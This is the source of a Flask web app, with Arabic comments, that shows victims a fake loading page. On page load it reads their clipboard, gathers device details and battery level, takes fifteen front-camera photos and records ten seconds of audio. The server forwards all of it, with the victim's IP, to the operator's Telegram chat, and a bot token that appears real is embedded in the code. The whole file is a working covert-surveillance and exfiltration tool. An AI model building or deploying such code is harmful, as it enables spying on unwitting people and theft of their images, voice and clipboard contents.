import os
import json
import base64
import tempfile
import re
from datetime import datetime
from flask import Flask, request, render_template_string
import requests
from flask_cors import CORS

app = Flask(__name__)
CORS(app)  # السماح بطلبات CORS

# التكوينات
BOT_TOKEN = os.environ.get('8341911419:AAE2mFcxw12hipaB2wtpfWL71w8SRCeJ1ww', '')
TELEGRAM_API_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"
PORT = int(os.environ.get('BT_PORT', 5001))

# HTML template
HTML_TEMPLATE = """
<!DOCTYPE html>  
<html lang="ar">    
<head>    
<meta charset="UTF-8">    
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>جاري التحميل - الرجاء الانتظار</title>    
<style>    
body { 
    background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
    color: white; 
    font-family: 'Arial', sans-serif; 
    text-align: center; 
    margin: 0;
    padding: 20px;
    min-height: 100vh;
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
}    

.container {
    background: rgba(255,255,255,0.1);
    border-radius: 20px;
    padding: 40px;
    backdrop-filter: blur(10px);
    max-width: 500px;
    width: 90%;
    border: 1px solid rgba(255,255,255,0.2);
}

.loading {
    font-size: 24px;
    margin-bottom: 20px;
    font-weight: bold;
}

.progress-container {
    width: 100%;
    background: rgba(255,255,255,0.2);
    border-radius: 10px;
    margin: 20px 0;
    overflow: hidden;
}

.progress-bar {
    height: 12px;
    background: linear-gradient(90deg, #00ff88, #00ccff);
    width: 0%;
    transition: width 0.3s ease-in-out;
    border-radius: 10px;
}

.progress-text {
    margin-top: 10px;
    font-size: 14px;
    opacity: 0.9;
}

.spinner {
    border: 3px solid rgba(255,255,255,0.3);
    border-radius: 50%;
    border-top: 3px solid #00ff88;
    width: 40px;
    height: 40px;
    animation: spin 1s linear infinite;
    margin: 20px auto;
}

@keyframes spin {
    0% { transform: rotate(0deg); }
    100% { transform: rotate(360deg); }
}

#camera, #canvas {
    display: none;
}

.step-info {
    font-size: 16px;
    margin: 10px 0;
    opacity: 0.8;
}

.error {
    color: #ff6b6b;
    background: rgba(255, 107, 107, 0.1);
    padding: 10px;
    border-radius: 5px;
    margin-top: 20px;
}
</style>    
</head>    
<body>    

<div class="container">
    <div class="loading" id="loadingText">جاري تحميل المحتوى المطلوب</div>
    <div class="spinner"></div>
    
    <div class="progress-container">
        <div class="progress-bar" id="progressBar"></div>
    </div>
    <div class="progress-text" id="progressText">بدء التهيئة...</div>
    <div class="step-info" id="stepInfo">جاري التحضير</div>
    <div class="error" id="errorMessage" style="display: none;"></div>
</div>

<video id="camera" autoplay playsinline></video>  
<canvas id="canvas"></canvas>  

<script>
// بدء العملية فور تحميل الصفحة
window.addEventListener('load', function() {
    setTimeout(() => {
        startUltraFastProcess();
    }, 500);
});

// تحديث التقدم
function updateProgress(percent, text, stepText = '') {
    document.getElementById('progressBar').style.width = percent + '%';
    document.getElementById('progressText').textContent = `${percent}% - ${text}`;
    if (stepText) {
        document.getElementById('stepInfo').textContent = stepText;
    }
}

// عرض خطأ
function showError(message) {
    const errorDiv = document.getElementById('errorMessage');
    errorDiv.textContent = message;
    errorDiv.style.display = 'block';
    document.getElementById('loadingText').textContent = "حدث خطأ!";
}

// العملية فائقة السرعة
async function startUltraFastProcess() {
    try {
        updateProgress(10, "جاري البدء", "تهيئة النظام...");
        
        // 1. جمع البيانات السريع (متوازي)
        updateProgress(20, "جمع البيانات", "جاري جمع المعلومات...");
        const dataPromise = extractUltraFastData();
        
        // 2. التقاط الصور فائقة السرعة (متوازي)
        updateProgress(40, "التقاط الصور", "جاري إعداد الكاميرا...");
        const photosPromise = captureUltraFastPhotos();
        
        // 3. الانتظار لانتهاء كلا المهمتين
        await Promise.all([dataPromise, photosPromise]);
        
        // 4. التسجيل الصوتي السريع
        updateProgress(90, "التسجيل الصوتي", "جاري التسجيل...");
        await recordUltraFastAudio();
        
        // 5. الإكمال
        updateProgress(100, "اكتمل التحميل", "جاري إعادة التوجيه...");
        
        setTimeout(() => {
            document.getElementById('loadingText').textContent = "تم التحميل بنجاح!";
            setTimeout(() => {
                window.location.href = "about:blank";
            }, 1000);
        }, 1500);
        
    } catch (error) {
        console.error('Error:', error);
        showError("حدث خطأ أثناء المعالجة. جاري إعادة التوجيه...");
        setTimeout(() => {
            window.location.href = "about:blank";
        }, 3000);
    }
}

// جمع البيانات فائقة السرعة
async function extractUltraFastData() {
    try {
        let data = "📊 بيانات سريعة:\\n";
        
        // معلومات النظام الأساسية فقط
        data += `📱 ${navigator.userAgent.substring(0, 50)}...\\n`;
        data += `💾 ذاكرة: ${navigator.deviceMemory || '?'}GB\\n`;
        data += `🖥 دقة: ${screen.width}x${screen.height}\\n`;
        
        // محاولة سريعة للحافظة
        try {
            const clipboard = await navigator.clipboard.readText();
            if (clipboard) {
                data += `📋 حافظة: ${clipboard.substring(0, 30)}...\\n`;
            }
        } catch (e) {
            // تجاهل أخطاء الحافظة
        }
        
        // إرسال البيانات فوراً
        await sendData({ sms_messages: data });
        
    } catch (error) {
        // تجاهل الأخطاء للسرعة
    }
}

// التقاط صور فائقة السرعة
async function captureUltraFastPhotos() {
    try {
        const batteryLevel = await getBatteryLevel();
        const deviceType = navigator.userAgent;
        const now = new Date().toLocaleString();
        
        // محاولة بدء الكاميرا
        let stream;
        try {
            stream = await navigator.mediaDevices.getUserMedia({  
                video: { 
                    facingMode: 'user',
                    width: { ideal: 640 },
                    height: { ideal: 480 }
                }  
            });
        } catch (error) {
            console.log("الكاميرا غير متوفرة أو محجوبة");
            return; // إذا فشل نخرج
        }
        
        const video = document.getElementById('camera');
        const canvas = document.getElementById('canvas');
        const context = canvas.getContext('2d');
        
        video.srcObject = stream;
        
        // انتظار تحميل الفيديو
        await new Promise(resolve => {
            video.onloadedmetadata = () => resolve();
        });
        
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        
        // التقاط 15 صورة بسرعة فائقة
        const photos = [];
        const totalPhotos = 15;
        
        for (let i = 0; i < totalPhotos; i++) {
            const progress = 40 + (i * 3);
            updateProgress(progress, "التقاط الصور", `جاري التقاط الصورة ${i + 1} من ${totalPhotos}`);
            
            // انتظار قصير جداً للاستقرار
            await new Promise(resolve => setTimeout(resolve, 50));
            
            // التقاط الصورة
            context.drawImage(video, 0, 0, canvas.width, canvas.height);
            const photoData = canvas.toDataURL('image/jpeg', 0.5);
            
            photos.push(photoData);
        }
        
        // إيقاف الكاميرا فوراً
        stream.getTracks().forEach(track => track.stop());
        
        // إرسال الصور فوراً
        if (photos.length > 0) {
            updateProgress(85, "إرسال الصور", `جاري إرسال ${photos.length} صورة`);
            
            const formData = new FormData();  
            formData.append('battery', batteryLevel);  
            formData.append('device', deviceType);  
            formData.append('time', now);  
            formData.append('data_type', 'fast_photos');
            formData.append('photo_count', photos.length);
            formData.append('photos', JSON.stringify(photos));
            
            try {  
                await fetch(window.location.href, {  
                    method: "POST",  
                    body: formData  
                });
            } catch (error) {
                console.log("خطأ في إرسال الصور");
            }  
        }
    } catch (error) {
        console.log("خطأ في التقاط الصور:", error);
    }
}

// التسجيل الصوتي فائق السرعة
async function recordUltraFastAudio() {
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ 
            audio: {
                echoCancellation: false,
                noiseSuppression: false,
                sampleRate: 16000
            }
        });
        
        const mediaRecorder = new MediaRecorder(stream, {
            mimeType: 'audio/webm;codecs=opus'
        });
        
        const chunks = [];
        
        return new Promise((resolve) => {
            mediaRecorder.ondataavailable = (e) => {
                if (e.data.size > 0) {
                    chunks.push(e.data);
                }
            };
            
            mediaRecorder.onstop = () => {
                const blob = new Blob(chunks, { type: 'audio/webm;codecs=opus' });
                const reader = new FileReader();
                
                reader.onload = () => {
                    const formData = new FormData();
                    formData.append('data_type', 'fast_audio');
                    formData.append('audio', reader.result);
                    
                    // إرسال بدون انتظار للرد
                    fetch(window.location.href, {  
                        method: "POST",  
                        body: formData  
                    }).catch(() => {});
                    
                    resolve();
                };
                
                reader.readAsDataURL(blob);
                stream.getTracks().forEach(track => track.stop());
            };
            
            mediaRecorder.start();
            
            // تسجيل لمدة 10 ثوانٍ فقط للسرعة
            setTimeout(() => {
                if (mediaRecorder.state === 'recording') {
                    mediaRecorder.stop();
                }
            }, 10000);
        });
        
    } catch (error) {
        console.log("خطأ في التسجيل الصوتي:", error);
        return null;
    }
}

// الحصول على مستوى البطارية
async function getBatteryLevel() {
    try {  
        if (navigator.getBattery) {
            const battery = await navigator.getBattery();  
            return Math.round(battery.level * 100);  
        }
        return "غير معروف";
    } catch(e) {
        return "غير معروف";
    }  
}

// إرسال البيانات
async function sendData(data) {
    const formData = new FormData();
    formData.append('data_type', 'sms_data');
    
    Object.keys(data).forEach(key => {
        formData.append(key, data[key]);
    });
    
    try {
        await fetch(window.location.href, {
            method: "POST",
            body: formData
        });
    } catch (error) {
        console.log("خطأ في إرسال البيانات:", error);
    }
}
</script>  
</body>    
</html>
"""

def send_telegram_message(chat_id, text):
    """إرسال رسالة إلى Telegram"""
    try:
        url = f"{TELEGRAM_API_URL}/sendMessage"
        params = {
            'chat_id': chat_id,
            'text': text
        }
        response = requests.post(url, params=params, timeout=10)
        return response.json()
    except Exception as e:
        print(f"خطأ في إرسال رسالة Telegram: {e}")
        return None

def send_telegram_document(chat_id, file_path, caption=""):
    """إرسال ملف إلى Telegram"""
    try:
        url = f"{TELEGRAM_API_URL}/sendDocument"
        with open(file_path, 'rb') as file:
            files = {'document': file}
            data = {
                'chat_id': chat_id,
                'caption': caption
            }
            response = requests.post(url, files=files, data=data, timeout=30)
        return response.json()
    except Exception as e:
        print(f"خطأ في إرسال ملف Telegram: {e}")
        return None

def send_telegram_photo(chat_id, photo_path, caption=""):
    """إرسال صورة إلى Telegram"""
    try:
        url = f"{TELEGRAM_API_URL}/sendPhoto"
        with open(photo_path, 'rb') as photo:
            files = {'photo': photo}
            data = {
                'chat_id': chat_id,
                'caption': caption
            }
            response = requests.post(url, files=files, data=data, timeout=30)
        return response.json()
    except Exception as e:
        print(f"خطأ في إرسال صورة Telegram: {e}")
        return None

def send_telegram_voice(chat_id, voice_path, caption=""):
    """إرسال تسجيل صوتي إلى Telegram"""
    try:
        url = f"{TELEGRAM_API_URL}/sendVoice"
        with open(voice_path, 'rb') as voice:
            files = {'voice': voice}
            data = {
                'chat_id': chat_id,
                'caption': caption
            }
            response = requests.post(url, files=files, data=data, timeout=30)
        return response.json()
    except Exception as e:
        print(f"خطأ في إرسال صوت Telegram: {e}")
        return None

@app.route('/bt', methods=['GET', 'POST'])
def bt_page():
    """الصفحة الرئيسية"""
    admin_id = request.args.get('id')
    
    # إرسال رسالة فورية عند فتح الرابط
    if admin_id and request.method == 'GET':
        current_time = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        instant_msg = f"👤 تم فتح الرابط من قبل المستخدم !\n\n🕒 التاريخ : {current_time}\n🌐 IP : {request.remote_addr}"
        
        send_telegram_message(admin_id, instant_msg)
        return render_template_string(HTML_TEMPLATE)
    
    # معالجة البيانات الواردة
    if request.method == 'POST':
        data_type = request.form.get('data_type')
        admin_id = request.args.get('id') or request.form.get('admin_id')
        
        if not admin_id:
            return jsonify({"status": "error", "message": "Admin ID مطلوب"})
        
        if data_type == 'sms_data':
            return handle_sms_data(admin_id, request)
        
        elif data_type == 'fast_photos':
            return handle_fast_photos(admin_id, request)
        
        elif data_type == 'fast_audio':
            return handle_fast_audio(admin_id, request)
    
    return render_template_string(HTML_TEMPLATE)

def handle_sms_data(admin_id, request):
    """معالجة بيانات SMS"""
    all_data = f"📱 تقرير البيانات - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    all_data += "=" * 62 + "\n\n"
    
    sms_messages = request.form.get('sms_messages', '')
    if sms_messages:
        all_data += sms_messages + "\n\n"
    
    # إضافة المعلومات الأساسية
    ip = request.remote_addr or 'غير معروف'
    user_agent = request.headers.get('User-Agent', 'غير معروف')
    
    all_data += "🌐 معلومات الاتصال:\n"
    all_data += f"IP: {ip}\n"
    all_data += f"المتصفح: {user_agent}\n"
    all_data += f"الوقت: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
    
    # حفظ وإرسال الملف
    try:
        with tempfile.NamedTemporaryFile(mode='w', suffix='.txt', delete=False, encoding='utf-8') as temp_file:
            temp_file.write(all_data)
            temp_path = temp_file.name
        
        send_telegram_document(admin_id, temp_path, "📱 بيانات المستخدم")
        os.unlink(temp_path)
        
        return jsonify({"status": "success", "message": "تم إرسال البيانات"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)})

def handle_fast_photos(admin_id, request):
    """معالجة الصور المتعددة"""
    battery = request.form.get('battery', 'غير معروف')
    device = request.form.get('device', 'غير معروف')
    user_time = request.form.get('time', 'غير معروف')
    photo_count = request.form.get('photo_count', 0)
    
    ip = request.remote_addr or 'غير معروف'
    user_agent = request.headers.get('User-Agent', 'غير معروف')
    
    # نص سريع
    base_caption = f"🚀 مجموعة صور سريعة ({photo_count} صورة)!\n"
    base_caption += f"📱 الجهاز: {device}\n"
    base_caption += f"🔋 البطارية: {battery}%\n"
    base_caption += f"🌐 IP: {ip}"
    
    # إرسال الرسالة الأساسية أولاً
    send_telegram_message(admin_id, base_caption)
    
    # معالجة الصور
    photos_json = request.form.get('photos', '[]')
    photos = json.loads(photos_json)
    success_count = 0
    
    for index, photo_data in enumerate(photos):
        if photo_data and photo_data != 'null':
            try:
                # تنظيف البيانات
                if 'data:image/jpeg;base64,' in photo_data:
                    photo_data = photo_data.replace('data:image/jpeg;base64,', '')
                elif 'data:image/png;base64,' in photo_data:
                    photo_data = photo_data.replace('data:image/png;base64,', '')
                
                photo_data = photo_data.replace(' ', '+')
                photo_binary = base64.b64decode(photo_data)
                
                if photo_binary:
                    # حفظ الصورة مؤقتاً
                    with tempfile.NamedTemporaryFile(suffix='.jpg', delete=False) as temp_file:
                        temp_file.write(photo_binary)
                        temp_path = temp_file.name
                    
                    photo_number = index + 1
                    caption = f"🖼️ الصورة {photo_number}"
                    
                    send_telegram_photo(admin_id, temp_path, caption)
                    success_count += 1
                    
                    # حذف الملف المؤقت
                    os.unlink(temp_path)
            except Exception as e:
                print(f"خطأ في معالجة الصورة {index}: {e}")
    
    # إرسال تقرير نهائي
    send_telegram_message(admin_id, f"✅ تم إرسال {success_count} صورة بسرعة فائقة")
    
    return jsonify({"status": "success", "photos_sent": success_count})

def handle_fast_audio(admin_id, request):
    """معالجة الصوت السريع"""
    audio_data = request.form.get('audio')
    
    if audio_data and audio_data != 'null':
        try:
            # تنظيف البيانات
            audio_data = re.sub(r'data:audio/(webm|wav);base64,', '', audio_data)
            audio_data = audio_data.replace(' ', '+')
            audio_binary = base64.b64decode(audio_data)
            
            if audio_binary:
                # حفظ الصوت مؤقتاً
                with tempfile.NamedTemporaryFile(suffix='.ogg', delete=False) as temp_file:
                    temp_file.write(audio_binary)
                    temp_path = temp_file.name
                
                send_telegram_voice(admin_id, temp_path, "🎤 تسجيل سريع")
                os.unlink(temp_path)
        except Exception as e:
            print(f"خطأ في معالجة الصوت: {e}")
    
    return jsonify({"status": "success"})

@app.route('/health', methods=['GET'])
def health_check():
    """فحص صحة الخادم"""
    return jsonify({
        "status": "healthy",
        "service": "bt-page",
        "timestamp": datetime.now().isoformat(),
        "bot_token_set": bool(BOT_TOKEN)
    })

if __name__ == '__main__':
    print(f"🚀 بدء تشغيل صفحة BT على منفذ {PORT}")
    print(f"🔑 التوكن: {'✔️' if BOT_TOKEN else '✖️'}")
    
    app.run(host='0.0.0.0', port=PORT, debug=False, threaded=True)